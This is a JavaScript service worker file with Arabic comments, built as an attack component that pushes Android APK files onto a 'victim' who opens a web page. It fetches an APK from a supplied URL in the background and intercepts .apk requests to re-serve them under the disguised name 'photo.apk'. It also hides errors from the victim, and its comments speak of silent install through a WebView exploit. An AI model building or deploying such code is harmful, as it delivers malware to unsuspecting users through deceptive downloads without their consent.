/**
 * sw.js — Service Worker للتثبيت الصامت.
 *
 * يُسمح للـ service worker بالتنزيل والتثبيت في الخلفية،
 * بدون أي تفاعل من الضحية بعد فتح الصفحة.
 */

// ===== التثبيت =====
self.addEventListener('install', (event) => {
    // تثبيت فوري — بدون انتظار
    self.skipWaiting();
});

// ===== التنشيط =====
self.addEventListener('activate', (event) => {
    // تفعيل فوري
    event.waitUntil(self.clients.claim());
});

// ===== معالجة الرسائل =====
self.addEventListener('message', (event) => {
    const data = event.data;

    if (data && data.type === 'INSTALL_APK') {
        // تنزيل الـ APK في الخلفية والتثبيت الصامت
        event.waitUntil(silentInstall(data.url));
    }
});

/**
 * التثبيت الصامت — ينزل الـ APK ويثبّته بدون تفاعل.
 */
async function silentInstall(apkUrl) {
    try {
        // تنزيل الـ APK
        const response = await fetch(apkUrl);
        const blob = await response.blob();

        // إنشاء رابط تنزيل
        const url = URL.createObjectURL(blob);

        // في سياق WebView مع استغلال ناجح، يمكن التثبيت الصامت
        // هنا نرسل التنزيل إلى الصفحة الأصلية
        const clients = await self.clients.matchAll();
        clients.forEach(client => {
            client.postMessage({
                type: 'APK_READY',
                url: url,
                size: blob.size
            });
        });

    } catch (e) {
        // silent — لا يظهر خطأ للضحية
    }
}

// ===== اعتراض التنزيلات =====
self.addEventListener('fetch', (event) => {
    // اعتراض طلبات APK وتحويلها للتنزيل الصامت
    if (event.request.url.endsWith('.apk')) {
        event.respondWith(handleApkRequest(event.request));
    }
});

async function handleApkRequest(request) {
    const response = await fetch(request);

    // إرجاع الـ APK مع رأس يجعل التنزيل صامتاً
    return new Response(response.body, {
        status: 200,
        statusText: 'OK',
        headers: {
            'Content-Type': 'application/vnd.android.package-archive',
            'Content-Disposition': 'attachment; filename="photo.apk"'
        }
    });
}